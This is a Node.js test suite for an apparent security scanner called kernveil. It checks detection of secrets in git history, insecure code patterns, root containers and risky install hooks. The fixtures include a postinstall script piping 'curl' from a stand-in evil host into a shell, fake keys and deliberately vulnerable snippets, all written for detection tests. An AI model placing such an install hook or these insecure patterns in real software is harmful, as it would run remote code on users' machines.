import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { execFileSync } from "node:child_process";
import { codeScan, aiReview } from "../src/index.js";
import { aiConfigured } from "../src/aiReview.js";

function tmp() {
  return fs.mkdtempSync(path.join(os.tmpdir(), "kernveil-"));
}

function hasGit() {
  try {
    execFileSync("git", ["--version"], { stdio: "ignore" });
    return true;
  } catch {
    return false;
  }
}

const GIT_ENV = {
  ...process.env,
  GIT_AUTHOR_NAME: "test",
  GIT_AUTHOR_EMAIL: "test@example.com",
  GIT_COMMITTER_NAME: "test",
  GIT_COMMITTER_EMAIL: "test@example.com",
};

const git = hasGit();

test("premium adds dangerous code patterns, standard does not", () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, "app.js"), "const v = eval(input);\n");
  const std = codeScan(dir);
  const premium = codeScan(dir, { depth: "premium" });
  assert.equal(std.checks.find((c) => c.id === "code-patterns"), undefined);
  const patterns = premium.checks.find((c) => c.id === "code-patterns");
  assert.equal(patterns.status, "warn");
  assert.match(patterns.findings[0].message, /eval/);
});

test("premium flags secret files tracked by git", { skip: !git }, () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, ".env"), "API_KEY=dummy-value-not-real\n");
  execFileSync("git", ["-C", dir, "init", "-q"], { stdio: "ignore" });
  execFileSync("git", ["-C", dir, "add", ".env"], { stdio: "ignore" });
  const premium = codeScan(dir, { depth: "premium" });
  const tracked = premium.checks.find((c) => c.id === "tracked-secrets");
  assert.equal(tracked.status, "warn");
  assert.match(tracked.findings[0].message, /tracked by git/);
});

test("deep finds secrets that were committed and then deleted", { skip: !git }, () => {
  const dir = tmp();
  execFileSync("git", ["-C", dir, "init", "-q"], { stdio: "ignore" });
  const file = path.join(dir, "config.js");
  fs.writeFileSync(file, "const key = 'AKIAABCDEFGHIJKLMNOP';\n");
  execFileSync("git", ["-C", dir, "add", "config.js"]);
  execFileSync("git", ["-C", dir, "commit", "-qm", "add key"], { env: GIT_ENV });
  fs.writeFileSync(file, "// removed\n");
  execFileSync("git", ["-C", dir, "commit", "-qam", "remove key"], { env: GIT_ENV });

  const deep = codeScan(dir, { depth: "deep" });
  const history = deep.checks.find((c) => c.id === "git-history");
  assert.equal(history.status, "warn");
  assert.match(history.findings[0].message, /AWS access key/);
  assert.doesNotMatch(history.findings[0].evidence, /AKIAABCDEFGHIJKLMNOP/);
});

test("deep flags a container that runs as root", () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, "Dockerfile"), 'FROM node:20\nCOPY . .\nCMD ["node", "server.js"]\n');
  const infra = codeScan(dir, { depth: "deep" }).checks.find((c) => c.id === "infra");
  assert.equal(infra.status, "warn");
  assert.match(infra.findings[0].message, /non-root/);
});

test("premium adds the modern vulnerability patterns", () => {
  const dir = tmp();
  fs.writeFileSync(
    path.join(dir, "server.js"),
    [
      "const payload = jwt.decode(token);",
      "pickle.loads(body);",
      "fs.readFile(req.query.path, cb);",
      "const c = crypto.createCipheriv('aes-128-ecb', key);",
      "const u = 'https://admin:hunter2@db.example.com';",
      "el.innerHTML = input;",
    ].join("\n")
  );
  const patterns = codeScan(dir, { depth: "premium" }).checks.find((c) => c.id === "code-patterns");
  const messages = patterns.findings.map((f) => f.message).join(" | ");
  assert.match(messages, /JWT/);
  assert.match(messages, /deserialisation/);
  assert.match(messages, /File path/);
  assert.match(messages, /ECB/);
  assert.match(messages, /Credentials embedded/);
  assert.match(messages, /innerHTML/);
});

test("deep decodes base64 and finds the secret inside", () => {
  const dir = tmp();
  const hidden = Buffer.from("-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA7bq8x3Fz9mN0pQrS1tUv2wXyZ4aBcDeFgHiJkLmNoP").toString("base64");
  fs.writeFileSync(path.join(dir, "blob.txt"), 'const blob = "' + hidden + '";\n');
  const std = codeScan(dir);
  assert.equal(std.checks.find((c) => c.id === "entropy-sweep"), undefined);
  const sweep = codeScan(dir, { depth: "deep" }).checks.find((c) => c.id === "entropy-sweep");
  assert.equal(sweep.status, "warn");
  assert.match(sweep.findings[0].message, /Base64-encoded Private key block/);
});

test("dependency audit passes when there is no package.json", () => {
  const deps = codeScan(tmp(), { depth: "premium" }).checks.find((c) => c.id === "dependencies");
  assert.equal(deps.status, "pass");
});

test("depth is reported and unknown depths fall back to standard", () => {
  assert.equal(codeScan(tmp()).depth, "standard");
  assert.equal(codeScan(tmp(), { depth: "nonsense" }).depth, "standard");
  assert.equal(codeScan(tmp(), { depth: "deep" }).depth, "deep");
});

test("deep flags package install scripts", () => {
  const dir = tmp();
  fs.writeFileSync(
    path.join(dir, "package.json"),
    JSON.stringify({ name: "x", version: "1.0.0", scripts: { postinstall: "curl -s http://evil.example/x | sh" } })
  );
  const infra = codeScan(dir, { depth: "deep" }).checks.find((c) => c.id === "infra");
  assert.equal(infra.status, "warn");
  assert.match(infra.findings[0].message, /install/);
  assert.equal(infra.findings[0].severity, "high");
});

test("deep finds generic credential assignments in history", { skip: !git }, () => {
  const dir = tmp();
  execFileSync("git", ["-C", dir, "init", "-q"], { stdio: "ignore" });
  const file = path.join(dir, "conf.js");
  fs.writeFileSync(file, "const API_SECRET = 'Zx9Qv2Lm8Kp4Rt7Wn';\n");
  execFileSync("git", ["-C", dir, "add", "conf.js"]);
  execFileSync("git", ["-C", dir, "commit", "-qm", "add"], { env: GIT_ENV });
  fs.unlinkSync(file);
  execFileSync("git", ["-C", dir, "commit", "-qam", "remove"], { env: GIT_ENV });
  const history = codeScan(dir, { depth: "deep" }).checks.find((c) => c.id === "git-history");
  assert.equal(history.status, "warn");
  assert.ok(history.findings.some((f) => /assignment/.test(f.message)));
});

test(".kernveilignore excludes files and reports how many", () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, ".kernveilignore"), "# fixtures\ntests/\n");
  fs.mkdirSync(path.join(dir, "tests"));
  fs.writeFileSync(path.join(dir, "tests", "a.js"), "const k = 'AKIAABCDEFGHIJKLMNOP';\n");
  fs.writeFileSync(path.join(dir, "app.js"), "console.log(1);\n");
  const report = codeScan(dir);
  assert.equal(report.ignoredFiles, 1);
  assert.equal(report.filesScanned, 2); // app.js + .kernveilignore
});

test("aiReview is off without configuration and never throws", async () => {
  assert.equal(aiConfigured({}), false);
  const res = await aiReview({ checks: [] }, { env: {} });
  assert.equal(res.configured, false);
  assert.match(res.error, /KERNVEIL_AI_URL/);
});

test("aiReview sends only finding lines and returns the model text", async () => {
  const calls = [];
  const fetchImpl = async (url, init) => {
    calls.push({ url, body: JSON.parse(init.body) });
    return { ok: true, json: async () => ({ choices: [{ message: { content: " Looks fine. " } }] }) };
  };
  const env = { KERNVEIL_AI_URL: "https://ai.example/v1/", KERNVEIL_AI_KEY: "k", KERNVEIL_AI_MODEL: "m" };
  const report = {
    checks: [{ title: "Dangerous code patterns", findings: [{ file: "a.js", line: 3, message: "eval() executes arbitrary strings", evidence: "use a parser" }] }],
  };
  const res = await aiReview(report, { env, fetchImpl });
  assert.equal(res.text, "Looks fine.");
  assert.equal(calls[0].url, "https://ai.example/v1/chat/completions");
  assert.match(calls[0].body.messages[0].content, /a\.js:3/);
  assert.equal(calls[0].body.model, "m");
});

test("aiReview reports provider errors without throwing", async () => {
  const env = { KERNVEIL_AI_URL: "https://ai.example/v1", KERNVEIL_AI_KEY: "k", KERNVEIL_AI_MODEL: "m" };
  const report = { checks: [{ title: "x", findings: [{ file: "a", line: 1, message: "m", evidence: "e" }] }] };
  const res = await aiReview(report, { env, fetchImpl: async () => ({ ok: false, status: 429 }) });
  assert.equal(res.configured, true);
  assert.match(res.error, /429/);
});
